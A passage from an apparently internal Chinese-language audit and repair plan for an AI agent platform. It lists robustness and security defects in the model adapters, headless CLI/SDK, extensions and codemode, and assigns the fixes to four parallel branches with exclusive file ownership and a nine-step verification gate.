  20. `clean_schema_for_gemini` 不清理 `$defs`/`$ref`/`const`/`default`/`title`/`oneOf`、无参工具塞空 `parameters`；Bedrock 忽略 `tool_choice="none"` 及指定函数 dict；Gemini 缺 `promptFeedback.blockReason` 报错；`structured_output` 与 `StaticApiKeyProvider` 未先归一化供应商别名。
- **`#23 无头 CLI / SDK`（`W34-P1-21` ~ `W34-P1-25`）**：
  21. JSON-RPC 单行 >64 KiB 直接抛 `ValueError` 崩溃（已实测）且无帧大小上限；
  22. 无 stdout 隔离（`logging.py` 硬编码 stdout 污染协议流）且主循环同步写 `sys.stdout` 可致管道死锁及 `BrokenPipeError` 链式崩溃；
  23. `workspace_root` 缺目录存在性、非根目录及 `validate_workspace_path` 白名单校验；
  24. RPC 错误文本未经过 `redact_secrets` 脱敏，`params.system_prompt` 可覆写服务端约束且非法类型不报错，`--api-key` 命令行参数入进程表；
  25. `session/reset`、`extensions/reload`、`stream_prompt`、`initialize` 缺并发互斥与中止清理；退出未关 HTTP client/LSP/cache 且 `reset_session` 泄漏 `_SESSION_READ_RECORDS`/`_SESSION_APPROVALS`/`_RECALLED_IDS_BY_SESSION` 全局字典；`SDKConfig.approval_mode` 非法值 fail-open。

---

## 第三部分：P2 级健壮性与测试盲区备忘

- **Wave 3（`#19` / `#24`）**：`get_dynamic_extension_records` 伪只读探测；`_probe_loaded_capabilities` 空注册表探测与挂载校验口径不一致；`auto_defer_if_needed` 死代码与手工复制字段漏字段风险；`protocols.py:374-378` 空转 `if` 及 `gateway.py:334` `extra_body` 浅覆盖；`loader.py:211-214, 259` 脆弱描述提取。
- **Wave 4 `#27`**：嵌套子工具调用缺流式事件与审计记录、丢弃图片、不感知 `steering`；`tools.batch` 未限长即物化列表；`test_wave4_codemode.py:231` 注释与断言不符（未实测 `plan` 拦截），覆盖率严重不足。
- **Wave 4 `#25`**：`/pkg` 不支持带引号空格路径、拼错 `--scope` 静默降级 `user`；`skills/registry.py` `RESERVED_BUILTIN_COMMANDS` 遗漏 `pkg`/`reload`/`skill`；`detect_source_type` 误将普通拼写错词外联 npm；`PathEscapeError` 返回 500；`InstalledPackageView` 前端无调用方死代码。
- **Wave 4 `#21`**：`catalog.py` 新 8 预设缺视觉/定价/缓存字段、`capabilities.py` 缺 `nova` 视觉与 `vertex`/`bedrock`/`azure` 缓存支持；`build_bedrock_url` 未 `urlsplit`、`build_azure_url` 尾斜杠边界及前端缺少端点/凭据格式提示。
- **Wave 4 `#23`**：JSON-RPC 2.0 `id` 类型/Notification/错误返回格式不一致；`json.dumps` 缺 `default=str`、自定义队列刷新滞后、`usage` 漏缓存 token 统计；`test_wave4_headless_rpc_sdk.py` 仅 2 条纯 Mock + `--no-extensions` 用例，未测真实子进程、真实 `HttpModelProvider`、交互超时与并发。

---

## 第四部分：4 组零文件冲突并行修复分组（`w34fix-a` ~ `w34fix-d`）

> **前提**：请先完成 `s4fix-a`~`e` 二轮收口并 `--no-ff` 合入安全基线（至少对齐 `runtime.py`、`prompts.py`、`base.py`、`logging.py`、`diagnostics.py`、`loop.py`、`chat_adapter.py`），再按下述严格互斥文件边界并行收口 Wave 3/4：

1. **`w34fix-a`（Wave 3 `#19` 动态扩展 + `#24` 约束采样/延迟工具安全与并发）**：
   - 独占文件：`backend/app/agent/loop.py`、`backend/app/agent/tools/{base,deferred}.py`、`backend/app/agent/bridge/chat_adapter.py`、`backend/app/agent/extensions/{api,loader,runner,hooks}.py`、`backend/app/agent/extensions/builtin/{mcp_skills_ext,plan_todo_ext,guard_ext,approval}.py`、`backend/app/api/extensions.py`、`backend/app/ai/structured_output.py`、`backend/tests/{test_constrained_sampling_and_deferred_tools,test_dynamic_extensions_reload}.py`
   - 负责：`W34-P0-20`~`24`、`W34-P1-1`~`3`，并将 `run_codemode` 与动态/延迟非只读工具一并纳入 `plan_todo_ext` 拦截与 `guard_ext`/`approval` 逐次审批。
2. **`w34fix-b`（Wave 4 `#21` 原生多云协议安全与端到端打通）**：
   - 独占文件：`backend/app/ai/{native_protocols,protocols,stream,gateway,catalog,credentials,http,model_directory,capabilities}.py`、`backend/app/agent/pipeline.py`、`backend/app/services/ai_settings_service.py`、`backend/app/core/security.py`、`frontend/src/features/settings/AiSettingsPanel.tsx`、`backend/tests/test_wave4_native_protocols.py`
   - 负责：`W34-P0-9`~`15`、`W34-P1-14`~`20`、`#21` P2 项，导出 `resolve_native_protocol_alias` 供 `w34fix-a` `structured_output.py` 调用，并确保 `CacheWarmingProvider.stream`（若需联动 `output_constraint` 则只读对齐参数签名）及 `s4fix` 相关文件不被回退。
3. **`w34fix-c`（Wave 4 `#25` 包管理器/UI 槽位 + `#27` Codemode 紧急止血与隔离重构）**：
   - 独占文件：`backend/app/agent/extensions/packages.py`、`backend/app/api/packages.py`、`backend/app/skills/registry.py`、`backend/app/services/chat/prepare.py`、`backend/app/agent/tools/codemode.py`、`backend/app/agent/extensions/builtin/codemode_ext.py`、`backend/app/core/config.py`、`frontend/src/features/chat/{ExtensionSlots.tsx,useChatSession.ts}`、`frontend/src/lib/{api.ts,types.ts}`、`backend/tests/{test_wave4_packages_ui_slots,test_wave4_codemode}.py`
   - 负责：`W34-P0-1`~`8`、`W34-P1-4`~`13`（除 `loop.py`/`plan_todo_ext.py`/`approval.py` 边界，该部分由 `w34fix-a` 协同完成）、`#25`/`#27` P2 项（其中 `#27` 先默关止血，彻底迁出主进程改强隔离沙箱后方可重开）。
4. **`w34fix-d`（Wave 4 `#23` 无头 CLI / JSON-RPC / SDK 与真实集成测试）**：
   - 独占文件：`backend/app/cli.py`、`backend/app/sdk.py`、`backend/tests/test_wave4_headless_rpc_sdk.py`
   - 负责：`W34-P0-16`~`19`、`W34-P1-21`~`25`、`#23` P2 项，补齐 Windows 真子进程 stdio、`HttpModelProvider`、默认扩展、超大帧与并发取消回归测试。

> **最终验收门槛**：全部修复分支独立复审通过后 `--no-ff` 合回 `main`，并与 `s4fix` 安全基线整合后复跑完整 **9 步校验**（`ruff format`、`ruff check`、`ruff format --check`、`alembic check` 单 head、`pytest`、`npm run lint`、`npm run typecheck`、`npm test`、`npm run build`）全部全绿，暂不主动 push 远端。
